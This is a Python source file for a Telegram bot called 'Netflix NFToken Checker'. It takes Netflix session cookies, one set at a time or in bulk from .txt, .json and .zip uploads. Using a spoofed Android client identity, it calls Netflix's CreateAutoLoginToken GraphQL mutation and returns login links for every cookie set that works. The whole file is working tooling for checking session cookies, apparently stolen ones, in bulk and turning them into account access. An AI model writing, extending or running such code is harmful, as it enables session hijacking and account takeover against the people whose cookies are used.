import html
import io
import json
import logging
import re
import zipfile
import hashlib
from datetime import datetime
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import quote

import requests
from telegram import Update
from telegram.constants import ChatAction
from telegram.ext import Application, CommandHandler, ContextTypes, MessageHandler, filters

MAX_FILE_SIZE = 20 * 1024 * 1024  # 20MB
logger = logging.getLogger(__name__)


class NetflixTokenChecker:
    def __init__(self) -> None:
        self.session = requests.Session()
        self.headers = {
            "User-Agent": (
                "com.netflix.mediaclient/70000 "
                "(Linux; U; Android 14; en-US; Pixel 8 Pro; "
                "Build/UP1A.231105.001; Cronet/131.0.0.0)"
            ),
            "Accept": "application/json, multipart/mixed",
            "Content-Type": "application/json",
            "Origin": "https://www.netflix.com",
            "Referer": "https://www.netflix.com/",
            "x-netflix.os-version": "14",
            "x-netflix.client-type": "android",
        }
        self.api_url = "https://android.prod.ftl.netflix.com/graphql"
        self.required_cookies = ["NetflixId", "SecureNetflixId"]
        self.optional_cookies = ["nfvdid"]
        self.cookie_name_map = {
            "netflixid": "NetflixId",
            "securenetflixid": "SecureNetflixId",
            "nfvdid": "nfvdid",
            "optanonconsent": "OptanonConsent",
        }
        self.create_token_query = (
            "mutation CreateAutoLoginToken($scope: TokenScope!) { "
            "createAutoLoginToken(scope: $scope) }"
        )
        self.create_token_query_hash = hashlib.sha256(
            self.create_token_query.encode("utf-8")
        ).hexdigest()

    def _normalize_cookie_key(self, key: str) -> Optional[str]:
        return self.cookie_name_map.get(key.strip().lower())

    def _has_required_cookies(self, cookie_dict: Dict[str, str]) -> bool:
        return all(cookie_dict.get(name) for name in self.required_cookies)

    @staticmethod
    def _looks_like_netflix_domain(domain: str) -> bool:
        lowered = domain.strip().lower()
        return not lowered or "netflix.com" in lowered

    @staticmethod
    def _extract_name_value_fields(cookie_obj: Dict[str, Any]) -> Tuple[Optional[str], Optional[str]]:
        name_keys = ("name", "Name", "key", "Key", "cookieName", "cookie_name")
        value_keys = ("value", "Value", "content", "Content", "cookieValue", "cookie_value")

        raw_name = next((cookie_obj.get(k) for k in name_keys if cookie_obj.get(k) is not None), None)
        raw_value = next((cookie_obj.get(k) for k in value_keys if cookie_obj.get(k) is not None), None)

        if raw_name is None or raw_value is None:
            return None, None
        return str(raw_name).strip(), str(raw_value).strip()

    def _dedupe_cookie_sets(self, cookie_sets: List[Dict[str, str]]) -> List[Dict[str, str]]:
        unique: List[Dict[str, str]] = []
        seen = set()
        for cookie_dict in cookie_sets:
            normalized: Dict[str, str] = {}
            for key, value in cookie_dict.items():
                canonical = self._normalize_cookie_key(str(key))
                if not canonical:
                    continue
                value_str = str(value).strip()
                if value_str:
                    normalized[canonical] = value_str
            if not normalized:
                continue
            signature = tuple(sorted(normalized.items()))
            if signature not in seen:
                seen.add(signature)
                unique.append(normalized)
        return unique

    def _prefer_complete_cookie_sets(self, cookie_sets: List[Dict[str, str]]) -> List[Dict[str, str]]:
        complete = [
            cookie_dict
            for cookie_dict in cookie_sets
            if self._has_required_cookies(cookie_dict)
        ]
        return complete if complete else cookie_sets

    def parse_netscape_cookie_line(self, line: str) -> Dict[str, str]:
        cleaned = line.strip()
        if cleaned.startswith("#HttpOnly_"):
            cleaned = cleaned[len("#HttpOnly_"):]
        parts = cleaned.split("\t")
        if len(parts) < 7:
            parts = re.split(r"\s+", cleaned, maxsplit=6)
        if len(parts) >= 7:
            name = self._normalize_cookie_key(parts[5])
            value = parts[6].strip()
            if name and value:
                return {name: value}
        return {}

    def parse_netscape_cookies(self, content: str) -> List[Dict[str, str]]:
        cookies_list: List[Dict[str, str]] = []
        current_cookie_set: Dict[str, str] = {}
        for raw_line in content.splitlines():
            line = raw_line.strip()
            if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")):
                continue
            cookie = self.parse_netscape_cookie_line(line)
            if not cookie:
                continue
            current_cookie_set.update(cookie)
            if self._has_required_cookies(current_cookie_set):
                cookies_list.append(current_cookie_set.copy())
                current_cookie_set = {}
        if current_cookie_set and self._has_required_cookies(current_cookie_set):
            cookies_list.append(current_cookie_set.copy())
        return self._prefer_complete_cookie_sets(self._dedupe_cookie_sets(cookies_list))

    def _extract_cookies_from_json_data(self, data: Any) -> List[Dict[str, str]]:
        cookie_sets: List[Dict[str, str]] = []

        def walk(node: Any) -> List[Dict[str, str]]:
            collected: List[Dict[str, str]] = []

            if isinstance(node, list):
                merged: Dict[str, str] = {}
                for item in node:
                    if isinstance(item, dict):
                        name = item.get("name") or item.get("Name") or item.get("key")
                        value = item.get("value") or item.get("Value")
                        if name and value:
                            canonical = self._normalize_cookie_key(str(name))
                            if canonical:
                                merged[canonical] = str(value).strip()
                if merged:
                    collected.append(merged)
                return collected

            if isinstance(node, dict):
                direct: Dict[str, str] = {}
                for k, v in node.items():
                    canonical = self._normalize_cookie_key(str(k))
                    if canonical and v is not None:
                        direct[canonical] = str(v).strip()
                if direct:
                    collected.append(direct)

                for v in node.values():
                    if isinstance(v, (dict, list)):
                        collected.extend(walk(v))
            return collected

        cookie_sets.extend(walk(data))
        return self._prefer_complete_cookie_sets(self._dedupe_cookie_sets(cookie_sets))

    def _extract_cookies_from_json_data_v2(self, data: Any) -> List[Dict[str, str]]:
        cookie_sets: List[Dict[str, str]] = []

        def walk(node: Any) -> List[Dict[str, str]]:
            collected: List[Dict[str, str]] = []

            if isinstance(node, list):
                merged: Dict[str, str] = {}
                for item in node:
                    if isinstance(item, dict):
                        name, value = self._extract_name_value_fields(item)
                        if not name or not value:
                            continue

                        domain = str(item.get("domain") or item.get("Domain") or "").strip()
                        if not self._looks_like_netflix_domain(domain):
                            continue

                        canonical = self._normalize_cookie_key(name)
                        if canonical:
                            merged[canonical] = value

                if merged:
                    collected.append(merged)

                for item in node:
                    if isinstance(item, (dict, list)):
                        collected.extend(walk(item))
                return collected

            if isinstance(node, dict):
                direct: Dict[str, str] = {}
                for key, value in node.items():
                    canonical = self._normalize_cookie_key(str(key))
                    if canonical and value is not None:
                        direct[canonical] = str(value).strip()
                if direct:
                    collected.append(direct)

                name, value = self._extract_name_value_fields(node)
                if name and value:
                    domain = str(node.get("domain") or node.get("Domain") or "").strip()
                    canonical = self._normalize_cookie_key(name)
                    if canonical and self._looks_like_netflix_domain(domain):
                        collected.append({canonical: value})

                for value in node.values():
                    if isinstance(value, (dict, list)):
                        collected.extend(walk(value))

            return collected

        cookie_sets.extend(walk(data))
        return self._prefer_complete_cookie_sets(self._dedupe_cookie_sets(cookie_sets))

    def extract_cookies_from_text(self, text: str) -> List[Dict[str, str]]:
        if not text or not isinstance(text, str):
            return []

        netscape = self.parse_netscape_cookies(text)
        if netscape:
            return netscape

        try:
            data = json.loads(text)
            if isinstance(data, str):
                data = json.loads(data)
            json_cookies = self._extract_cookies_from_json_data_v2(data)
            if json_cookies:
                return json_cookies
        except Exception:
            pass

        robust = self._robust_extract_messy_paste(text)
        if robust:
            return robust

        cookie_dict: Dict[str, str] = {}
        for chunk in re.split(r"[;\r\n]+", text):
            chunk = chunk.strip()
            if "=" in chunk:
                key, value = chunk.split("=", 1)
                canonical = self._normalize_cookie_key(key.strip())
                if canonical and value.strip():
                    cookie_dict[canonical] = value.strip()
        if cookie_dict:
            return self._prefer_complete_cookie_sets(self._dedupe_cookie_sets([cookie_dict]))
        return []

    def _robust_extract_messy_paste(self, text: str) -> List[Dict[str, str]]:
        cookie_dict: Dict[str, str] = {}
        match = re.search(r"(?i)SecureNetflixId\s+([v%3D][^\s;]+)", text)
        if match:
            cookie_dict["SecureNetflixId"] = match.group(1)
        match = re.search(r"(?i)NetflixId\s+(ct%3D[^\s;]+)", text)
        if match:
            cookie_dict["NetflixId"] = match.group(1)
        match = re.search(r"(?i)nfvdid\s+([BQ][^\s;]+)", text)
        if match:
            cookie_dict["nfvdid"] = match.group(1)
        if cookie_dict:
            return self._prefer_complete_cookie_sets(self._dedupe_cookie_sets([cookie_dict]))
        return []

    def build_cookie_string(self, cookie_dict: Dict[str, str]) -> str:
        ordered_keys = [k for k in (self.required_cookies + self.optional_cookies) if k in cookie_dict]
        extra_keys = [k for k in cookie_dict.keys() if k not in ordered_keys]
        keys = ordered_keys + extra_keys
        return "; ".join(f"{k}={cookie_dict[k]}" for k in keys)

    def check_cookie(self, cookie_dict: Dict[str, str]) -> Tuple[bool, Optional[str], Optional[str]]:
        missing = [cookie for cookie in self.required_cookies if not cookie_dict.get(cookie)]
        if missing:
            return False, None, f"Missing required cookies: {', '.join(missing)}"

        payload = {
            "operationName": "CreateAutoLoginToken",
            "variables": {"scope": "WEBVIEW_MOBILE_STREAMING"},
            "query": self.create_token_query,
            "extensions": {
                "persistedQuery": {
                    "version": 1,
                    "sha256Hash": self.create_token_query_hash,
                }
            },
        }

        headers = self.headers.copy()
        headers["Cookie"] = self.build_cookie_string(cookie_dict)

        try:
            response = self.session.post(self.api_url, headers=headers, json=payload, timeout=25)
        except Exception as exc:
            return False, None, f"Request error: {exc}"

        if response.status_code != 200:
            return False, None, f"HTTP {response.status_code}: {response.text[:200]}"

        try:
            data = response.json()
        except ValueError:
            return False, None, "Non-JSON response"

        if not isinstance(data, dict):
            return False, None, f"Unexpected JSON type: {type(data).__name__}"

        data_node = data.get("data")
        token_data = data_node.get("createAutoLoginToken") if isinstance(data_node, dict) else None
        token = None
        if isinstance(token_data, dict):
            token = token_data.get("token") or token_data.get("value")
        elif isinstance(token_data, str):
            token = token_data

        if token and isinstance(token, str):
            clean = token.strip()
            if len(clean) >= 20 and " " not in clean:
                return True, clean, None

        errors = data.get("errors")
        if errors:
            return False, None, f"API Error: {json.dumps(errors, ensure_ascii=False)[:350]}"

        return False, None, f"Unexpected response: {str(data)[:350]}"

    @staticmethod
    def format_nftoken_link(token: str) -> str:
        return f"https://www.netflix.com/?nftoken={quote(token, safe='')}"


checker = NetflixTokenChecker()


def _cookie_preview(cookie_dict: Dict[str, str], max_len: int = 30) -> str:
    lines: List[str] = []
    for key, value in cookie_dict.items():
        preview = value[:max_len] + ("..." if len(value) > max_len else "")
        lines.append(f"- {key}: {preview}")
    return "\n".join(lines) if lines else "None"


async def start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.effective_message:
        return
    await update.effective_message.reply_text(
        "\U0001F3AC <b>Netflix NFToken Checker</b> \u2728\n"
        "\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n"
        "\U0001F9F0 <b>Commands</b>\n"
        "\u2022 <code>/chk &lt;cookie&gt;</code> - Check one set\n"
        "\u2022 <code>/batch</code> - Upload .txt / .json / .zip\n"
        "\u2022 <code>/nfhelp</code> - Show help\n\n"
        "\u2705 <b>Supported Input</b>\n"
        "JSON, Netscape, raw paste\n"
        "\U0001F511 Required: <code>NetflixId</code>, <code>SecureNetflixId</code>\n"
        "\U0001F9E9 Optional: <code>nfvdid</code>",
        parse_mode="HTML",
    )


async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    await start(update, context)


async def check_single(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    message = update.effective_message
    if not message:
        return

    if update.effective_chat:
        await update.effective_chat.send_action(action=ChatAction.TYPING)

    if message.text:
        cookie_string = re.sub(r"^/chk(?:@\S+)?\s*", "", message.text, flags=re.IGNORECASE).strip()
    else:
        cookie_string = " ".join(context.args) if context.args else ""

    if not cookie_string:
        await message.reply_text(
            "\u26A0\uFE0F Please send cookies after <code>/chk</code>.\n"
            "Example:\n"
            "<code>/chk NetflixId=...; SecureNetflixId=...</code>",
            parse_mode="HTML",
        )
        return

    cookies_list = checker.extract_cookies_from_text(cookie_string)
    if not cookies_list:
        await message.reply_text(
            "\u274C <b>No valid Netflix cookies found.</b>\n\n"
            "\U0001F9EA Tip: Send full JSON/Netscape/raw cookie text.",
            parse_mode="HTML",
        )
        return

    cookie_dict = cookies_list[0]
    success, token, error = checker.check_cookie(cookie_dict)

    if success and token:
        link = checker.format_nftoken_link(token)
        token_html = html.escape(token)
        link_html = html.escape(link)
        await message.reply_text(
            "\u2705 <b>Success! Valid NFToken generated</b>\n"
            "\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n"
            f"\U0001F511 <b>NFToken:</b>\n<code>{token_html}</code>\n\n"
            f"\U0001F517 <b>Direct Link:</b>\n{link_html}\n\n"
            "\U0001F4F1 You can now use this to login to Netflix Mobile.",
            parse_mode="HTML",
            disable_web_page_preview=True,
        )
    else:
        error_html = html.escape(error or "Unknown error")
        detected_html = html.escape(_cookie_preview(cookie_dict))
        await message.reply_text(
            "\u274C <b>Failed to generate NFToken</b>\n"
            "\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n"
            f"\u26A0\uFE0F <b>Error:</b> {error_html}\n\n"
            f"\U0001F36A <b>Cookies detected:</b>\n<code>{detected_html}</code>",
            parse_mode="HTML",
        )


async def batch_command(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.effective_message:
        return

    context.user_data["batch_mode"] = True
    await update.effective_message.reply_text(
        "\U0001F4C2 <b>Batch Mode Enabled</b>\n\n"
        "\U0001F4E4 Upload a file now.\n\n"
        "<b>Accepted formats:</b>\n"
        "\u2022 <code>.txt</code> / <code>.json</code> (Netscape, raw, or JSON cookies)\n"
        "\u2022 <code>.zip</code> (contains multiple .txt/.json cookie files)\n\n"
        f"\U0001F4CF File size limit: <b>{MAX_FILE_SIZE // 1024 // 1024}MB</b>",
        parse_mode="HTML",
    )


async def handle_file(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    message = update.effective_message
    if not message or not message.document:
        return

    if not context.user_data.get("batch_mode", False):
        await message.reply_text(
            "\u26A0\uFE0F Use <code>/batch</code> first before uploading files.",
            parse_mode="HTML",
        )
        return

    context.user_data["batch_mode"] = False
    document = message.document

    if document.file_size and document.file_size > MAX_FILE_SIZE:
        await message.reply_text(
            f"\u274C File too large.\nMaximum size: <b>{MAX_FILE_SIZE // 1024 // 1024}MB</b>",
            parse_mode="HTML",
        )
        return

    if update.effective_chat:
        await update.effective_chat.send_action(action=ChatAction.TYPING)
    telegram_file = await document.get_file()
    file_content = io.BytesIO()
    await telegram_file.download_to_memory(file_content)
    file_content.seek(0)

    filename = document.file_name or "uploaded_file"
    filename_lower = filename.lower()
    all_cookies: List[Dict[str, object]] = []

    try:
        if filename_lower.endswith(".zip"):
            await message.reply_text(f"\U0001F5DC\uFE0F Processing zip file: <b>{html.escape(filename)}</b>", parse_mode="HTML")
            with zipfile.ZipFile(file_content) as zip_file:
                cookie_files = [
                    name
                    for name in zip_file.namelist()
                    if not name.endswith("/")
                    and (name.lower().endswith(".txt") or name.lower().endswith(".json"))
                ]

                if not cookie_files:
                    await message.reply_text("\u274C No .txt/.json files found in the zip archive.")
                    return

                await message.reply_text(f"\U0001F4C1 Found <b>{len(cookie_files)}</b> cookie files", parse_mode="HTML")
                for cookie_file in cookie_files:
                    with zip_file.open(cookie_file) as handle:
                        content = handle.read().decode("utf-8", errors="ignore")
                        for cookie_dict in checker.extract_cookies_from_text(content):
                            all_cookies.append({"source": cookie_file, "cookies": cookie_dict})

        elif filename_lower.endswith(".txt") or filename_lower.endswith(".json"):
            content = file_content.read().decode("utf-8", errors="ignore")
            for cookie_dict in checker.extract_cookies_from_text(content):
                all_cookies.append({"source": filename, "cookies": cookie_dict})
        else:
            await message.reply_text(
                "\u274C Unsupported file type.\nUpload <code>.txt</code>, <code>.json</code>, or <code>.zip</code> files.",
                parse_mode="HTML",
            )
            return

        if not all_cookies:
            await message.reply_text("\u274C No valid Netflix cookies found in the file.")
            return

        await message.reply_text(f"\U0001F50D Checking <b>{len(all_cookies)}</b> cookie sets...", parse_mode="HTML")
        results = []
        for index, item in enumerate(all_cookies, 1):
            success, token, error = checker.check_cookie(item["cookies"])
            result = {
                "source": item["source"],
                "success": success,
                "cookies": item["cookies"],
                "cookie_preview": "; ".join(
                    f"{k}={v[:15]}{'...' if len(v) > 15 else ''}"
                    for k, v in item["cookies"].items()
                ),
            }
            if success and token:
                result["token"] = token
                result["link"] = checker.format_nftoken_link(token)
            else:
                result["error"] = error
            results.append(result)

            if index % 5 == 0:
                await message.reply_text(f"\u23F3 Checked {index}/{len(all_cookies)} cookies...")

        total = len(results)
        success_count = sum(1 for result in results if result["success"])
        failed_count = total - success_count

        summary = (
            "\u2705 <b>Batch Check Complete</b>\n"
            "\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n"
            f"\U0001F4C4 <b>File:</b> {html.escape(filename)}\n"
            f"\U0001F7E2 <b>Successful:</b> {success_count}\n"
            f"\U0001F534 <b>Failed:</b> {failed_count}\n"
            f"\U0001F522 <b>Total:</b> {total}\n\n"
            "\U0001F4CE Detailed results file attached below."
        )

        output = io.StringIO()
        output.write("NETFLIX COOKIE CHECK RESULTS\n")
        output.write("=" * 60 + "\n\n")
        output.write(f"Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        output.write(f"File: {filename}\n")
        output.write(f"Success: {success_count}, Failed: {failed_count}\n\n")
        for index, result in enumerate(results, 1):
            output.write(f"[{index}] Source: {result['source']}\n")
            if result["success"]:
                output.write(f"    OK NFToken: {result['token']}\n")
                output.write(f"    Link: {result['link']}\n")
            else:
                output.write(f"    FAILED Error: {result['error']}\n")
            output.write(f"    Cookies: {result['cookie_preview']}\n")
            output.write("-" * 60 + "\n")

        await message.reply_text(summary, parse_mode="HTML")
        output.seek(0)
        await message.reply_document(
            document=io.BytesIO(output.getvalue().encode("utf-8")),
            filename=f"netflix_results_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt",
            caption="\U0001F4D1 Detailed results",
        )

    except zipfile.BadZipFile:
        await message.reply_text("\u274C Invalid zip file. Upload a valid .zip archive.")
    except Exception as exc:
        logger.exception("Error processing uploaded file")
        await message.reply_text(f"\u274C Error processing file: {exc}")


def register_handlers(application: Application):
    application.add_handler(CommandHandler("chk", check_single))
    application.add_handler(CommandHandler("batch", batch_command))
    application.add_handler(CommandHandler("nfhelp", help_command))
    application.add_handler(CommandHandler("nftoken", help_command))
    application.add_handler(MessageHandler(filters.Document.ALL, handle_file))
